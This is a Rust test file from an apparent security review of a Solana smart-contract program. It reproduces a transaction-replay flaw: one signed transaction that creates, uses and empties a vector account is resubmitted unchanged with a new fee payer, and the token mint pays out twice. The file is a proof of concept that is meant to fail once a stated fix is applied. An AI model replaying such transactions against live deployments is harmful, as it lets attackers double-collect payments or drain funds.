//! PROBE: passes only against the program as it is (f806f6c); with the fix in
//! `withdraw_fix.patch` the first submission fails with `Failure(2, Custom(8))`
//! (`FreshVector` at the `Passthrough`). To run: copy into Blueshift's `tests/`,
//! add `#[cfg(test)] mod withdraw_one_tx_replay;` to `tests/lib.rs`.
//! (Copied from the review's run; see `../FINDING-withdraw-fresh-vector.md`.)
//!
//! Review experiment: the one-transaction variant. The owner's transaction itself creates
//! the vector, acts with it and empties it: [Initialize (paid by a sponsor), Advance over the
//! first nonce, Passthrough(mint, Withdraw every lamport)]. Resubmitted unchanged in the same
//! slot with another fee payer (the sponsor's signer flag is in the signed message, so on a
//! cluster the sponsor must sign the replay), it re-creates the vector at the same first nonce
//! and lands again.

use ed25519_dalek::SigningKey;
use mollusk_svm::{program::keyed_account_for_system_program, result::types::TransactionResult};
use mollusk_svm_programs_token::token::{self, keyed_account};
use solana_account::Account;
use solana_address::Address;
use solana_program_option::COption;
use solana_program_pack::Pack;
use spl_token_interface::{
    instruction::mint_to,
    state::{Account as TokenAccount, AccountState, Mint},
};
use vector_core::{
    create_initialize_ed25519, create_passthrough_instruction, create_withdraw_subinstruction,
    ed25519_pubkey, find_vector_pda, sign_advance_instruction_ed25519, ED25519,
};

use crate::common::mollusk;

const SLOT: u64 = 7;
const PAYMENT: u64 = 10_000;

fn funded() -> Account {
    Account::new(10_000_000_000, 0, &Address::default())
}

fn account_after(result: &TransactionResult, address: &Address) -> Account {
    result.resulting_accounts.iter().find(|(k, _)| k == address).unwrap().1.clone()
}

fn token_amount(account: &Account) -> u64 {
    TokenAccount::unpack(&account.data).unwrap().amount
}

#[test]
fn one_transaction_create_use_reclaim_replays() {
    let mut mollusk = mollusk();
    token::add_program(&mut mollusk);
    mollusk.compute_budget.compute_unit_limit = 1_400_000;
    mollusk.warp_to_slot(SLOT);

    let key = SigningKey::from_bytes(&[9; 32]);
    let pubkey = ed25519_pubkey(&key);
    let (vector, _) = find_vector_pda(&ED25519, &pubkey);
    let rent = mollusk.sysvars.rent.minimum_balance(ED25519.account_len);
    let (system_program, system_program_account) = keyed_account_for_system_program();
    let (token_program, token_program_account) = keyed_account();
    let mint = Address::new_unique();
    let mint_account = token::create_account_for_mint(Mint {
        mint_authority: COption::Some(vector),
        supply: 0,
        decimals: 6,
        is_initialized: true,
        freeze_authority: COption::None,
    });
    let destination = Address::new_unique();
    let destination_account = token::create_account_for_token_account(TokenAccount {
        mint,
        owner: Address::new_unique(),
        amount: 0,
        delegate: COption::None,
        state: AccountState::Initialized,
        is_native: COption::None,
        delegated_amount: 0,
        close_authority: COption::None,
    });
    let drain = Address::new_unique();
    let sponsor = Address::new_unique();
    let mut init_ix = create_initialize_ed25519(&Address::new_unique(), &pubkey);
    init_ix.accounts[0].pubkey = sponsor;

    // The first nonce of this slot, learned off chain (here by running Initialize alone on a
    // scratch state in the same slot; nothing carries over between process_* calls).
    let probe = mollusk.process_transaction_instructions(
        &[init_ix.clone()],
        &[
            (sponsor, funded()),
            (vector, Account::default()),
            (system_program, system_program_account.clone()),
        ],
        Some(&sponsor),
    );
    assert!(probe.program_result.is_ok(), "{:?}", probe.program_result);
    let n0: [u8; 32] = account_after(&probe, &vector).data[..32].try_into().unwrap();

    let mint_ix = mint_to(&token::ID, &mint, &destination, &vector, &[], PAYMENT).unwrap();
    let withdraw_all = create_withdraw_subinstruction(&ED25519, &pubkey, &drain, rent);
    let passthrough = create_passthrough_instruction(&ED25519, &pubkey, &[mint_ix, withdraw_all]);
    let advance = sign_advance_instruction_ed25519(
        &key,
        &n0,
        std::slice::from_ref(&init_ix),
        std::slice::from_ref(&passthrough),
        None,
    );
    let t = vec![init_ix.clone(), advance, passthrough];

    let accounts = |dest: &Account, drain_acct: &Account, mint_acct: &Account, fee: &Address| {
        vec![
            (sponsor, funded()),
            (vector, Account::default()),
            (system_program, system_program_account.clone()),
            (token_program, token_program_account.clone()),
            (mint, mint_acct.clone()),
            (destination, dest.clone()),
            (drain, drain_acct.clone()),
            (*fee, funded()),
        ]
    };

    let f1 = Address::new_unique();
    let first = mollusk.process_transaction_instructions(
        &t,
        &accounts(&destination_account, &Account::new(0, 0, &Address::default()), &mint_account, &f1),
        Some(&f1),
    );
    assert!(first.program_result.is_ok(), "first: {:?}", first.program_result);
    assert_eq!(account_after(&first, &vector).lamports, 0, "emptied, so removed");
    assert_eq!(token_amount(&account_after(&first, &destination)), PAYMENT);

    // The vector was reaped (it is passed as Account::default() again). Same bytes, new fee payer.
    let f2 = Address::new_unique();
    let replay = mollusk.process_transaction_instructions(
        &t,
        &accounts(
            &account_after(&first, &destination),
            &account_after(&first, &drain),
            &account_after(&first, &mint),
            &f2,
        ),
        Some(&f2),
    );
    assert!(replay.program_result.is_ok(), "replay: {:?}", replay.program_result);
    assert_eq!(token_amount(&account_after(&replay, &destination)), 2 * PAYMENT, "paid twice");
}
